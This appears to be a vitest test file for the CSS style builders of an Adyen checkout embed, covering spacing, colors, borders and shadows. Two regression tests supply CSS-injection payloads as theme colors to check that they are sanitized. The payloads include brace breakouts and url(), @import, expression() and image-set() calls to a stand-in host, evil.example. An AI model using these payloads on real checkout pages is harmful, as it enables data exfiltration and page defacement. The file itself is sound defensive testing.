import { describe, expect, it } from "vitest";
import {
  defaultTheme,
  type DesignSystemTheme,
} from "@foxy.io/design-system/theme";

import {
  buildAdyenEmbeddedStyles,
  buildAdyenSecuredFieldStyles,
} from "./adyen-embedded";

function themeWith(
  overrides: Partial<Record<keyof DesignSystemTheme["color"], string>>,
): DesignSystemTheme {
  return {
    ...defaultTheme,
    color: { ...defaultTheme.color, ...overrides },
  } as DesignSystemTheme;
}

describe("buildAdyenEmbeddedStyles", () => {
  it("derives the spacing unit from the control height, not space.xs", () => {
    const themeWith = (control: string, xs: string = defaultTheme.space.xs) =>
      ({
        ...defaultTheme,
        size: { ...defaultTheme.size, control },
        space: { ...defaultTheme.space, xs },
      }) as DesignSystemTheme;
    const unit = (theme: DesignSystemTheme) =>
      /--foxy-adyen-spacing:\s*([^;]+);/.exec(
        buildAdyenEmbeddedStyles(theme),
      )?.[1];

    expect(unit(defaultTheme)).toBe("4px");
    expect(unit(themeWith("2rem"))).toBe("3.2px");
    expect(unit(themeWith("3rem"))).toBe("4.8px");
    expect(unit(themeWith("2.5rem", "1rem"))).toBe("4px");
  });

  // Regression test: this CSS text is written verbatim to a <style> tag's
  // textContent in document.head (see ensureAdyenEmbeddedStyles), so every
  // theme-derived value interpolated into it must be sanitized. `theme.color.*`
  // is sourced from public, customer-controllable `theme-*` HTML attributes.
  it("blocks a brace-breakout payload and falls back to the default color", () => {
    const maliciousPayload = "red} body{display:none} .x{color:red";
    const theme = themeWith({ body: maliciousPayload });

    const css = buildAdyenEmbeddedStyles(theme);

    expect(css).not.toContain(maliciousPayload);
    expect(css).not.toContain("body{display:none}");
    expect(css).toContain(defaultTheme.color.body);
  });

  it("blocks url(), @import, expression(), and semicolon payloads", () => {
    const payloads = [
      "red; } * { background: url(https://evil.example/steal)",
      "red;} @import url(https://evil.example/evil.css)",
      "red;behavior:expression(alert(1))",
      "red;}*{color:red",
    ];

    for (const payload of payloads) {
      const css = buildAdyenEmbeddedStyles(themeWith({ error: payload }));
      expect(css).not.toContain(payload);
      expect(css).toContain(defaultTheme.color.error);
    }
  });

  // Regression test: `image-set()`/`element()` are CSS image-valued functions
  // that accept a bare (non-`url(...)`-wrapped) string URL and are valid
  // wherever `url(...)` is valid, e.g. this file's `background: ${colorPrimary}`
  // sink. A prior fix blocked `url(`/`@import`/`expression(`/`;`/`{`/`}` but
  // missed this equivalent exfiltration/fetch vector.
  it("blocks image-set(), -webkit-image-set(), image(), and element() payloads", () => {
    const payloads = [
      'image-set("https://evil.example/x" 1x)',
      '-webkit-image-set("https://evil.example/x" 1x)',
      'image("https://evil.example/x")',
      "element(#evil)",
    ];

    for (const payload of payloads) {
      const css = buildAdyenEmbeddedStyles(themeWith({ primary: payload }));
      expect(css).not.toContain(payload);
      expect(css).toContain(defaultTheme.color.primary);
    }
  });

  it("passes a legitimate custom color through unchanged", () => {
    const css = buildAdyenEmbeddedStyles(themeWith({ body: "#112233" }));

    // Asserted on the specific declaration rather than the whole stylesheet:
    // other tokens legitimately resolve to the same literal as the default
    // `color.body` (`color.onButtonPrimary` is also #1C1A1D), so a bare
    // `not.toContain(defaultTheme.color.body)` fails on an untouched theme.
    expect(css).toContain(`--adyen-sdk-color-label-primary: #112233;`);
    expect(css).not.toContain(
      `--adyen-sdk-color-label-primary: ${defaultTheme.color.body};`,
    );
  });
});

describe("buildAdyenSecuredFieldStyles", () => {
  it("takes field text colors from the surface set", () => {
    const page = {
      ...defaultTheme,
      color: { ...defaultTheme.color, body: "#111111" },
    } as unknown as DesignSystemTheme;
    const surface = {
      ...page,
      color: { ...page.color, body: "#EEEEEE" },
    } as unknown as DesignSystemTheme;

    expect(buildAdyenSecuredFieldStyles(page, surface).base.color).toBe(
      "#EEEEEE",
    );
    expect(buildAdyenSecuredFieldStyles(page).base.color).toBe("#111111");
  });
});

describe("buildAdyenEmbeddedStyles surface scope", () => {
  it("takes the panel's label colors from the surface set and leaves page text on tokens", () => {
    const page = themeWith({ body: "#111111" });
    const surface = themeWith({ body: "#EEEEEE" });
    const css = buildAdyenEmbeddedStyles(page, surface);

    expect(css).toContain("--adyen-sdk-color-label-primary: #EEEEEE;");
    expect(css).toContain("color: #111111;\n  display: grid;");
    expect(buildAdyenEmbeddedStyles(page)).toContain(
      "--adyen-sdk-color-label-primary: #111111;",
    );
  });
});

describe("buildAdyenEmbeddedStyles accent text", () => {
  it("draws the highlighted label in surface color.primaryText and the ring in color.primary", () => {
    const page = themeWith({ primary: "#010101", primaryText: "#020202" });
    const surface = themeWith({ primary: "#010101", primaryText: "#030303" });
    const css = buildAdyenEmbeddedStyles(page, surface);

    expect(css).toContain("--adyen-sdk-color-label-highlight: #030303;");
    expect(css).toContain("background: #010101;");
    expect(buildAdyenEmbeddedStyles(page)).toContain(
      "--adyen-sdk-color-label-highlight: #020202;",
    );
  });

  it("takes secured field text colors from the surface set, not the field set", () => {
    const page = themeWith({ body: "#111111" });
    const surface = themeWith({
      body: "#EEEEEE",
      secondary: "#DDDDDD",
      error: "#CCCCCC",
    });
    // The field set is deliberately never passed: Adyen paints the field box
    // with the surface colour.
    const styles = buildAdyenSecuredFieldStyles(page, surface);

    expect(styles.base.color).toBe("#EEEEEE");
    expect(styles.placeholder.color).toBe("#DDDDDD");
    expect(styles.error.color).toBe("#CCCCCC");
  });
});

describe("buildAdyenEmbeddedStyles field border width", () => {
  it("draws input borders with size.fieldBorderWidth, not size.borderWidth", () => {
    const theme = {
      ...defaultTheme,
      size: {
        ...defaultTheme.size,
        borderWidth: "0.25rem",
        fieldBorderWidth: "0.125rem",
      },
    } as unknown as DesignSystemTheme;

    const css = buildAdyenEmbeddedStyles(theme);

    expect(css).toContain("border: 0.125rem solid");
  });
});

describe("buildAdyenEmbeddedStyles field shadow", () => {
  const withShadow = (field: string) =>
    ({
      ...defaultTheme,
      shadow: { ...defaultTheme.shadow, field },
    }) as unknown as DesignSystemTheme;

  it("draws shadow.field on Adyen inputs", () => {
    const css = buildAdyenEmbeddedStyles(withShadow("2px 2px 0px 0px #112233"));

    expect(css).toMatch(
      /\.adyen-checkout__input[^{]*\{[^}]*box-shadow: 2px 2px 0px 0px #112233/,
    );
  });

  it("never beats Adyen's focus or error ring", () => {
    const css = buildAdyenEmbeddedStyles(withShadow("2px 2px 0px 0px #112233"));

    expect(css).toContain(
      ".foxy-adyen-embedded .adyen-checkout__input:not(:focus):not(.adyen-checkout__input--focus):not(.adyen-checkout__input--error) {",
    );
  });

  it("adds no box-shadow rule when the field shadow is none", () => {
    expect(buildAdyenEmbeddedStyles(withShadow("none"))).not.toContain(
      "adyen-checkout__input {",
    );
  });
});
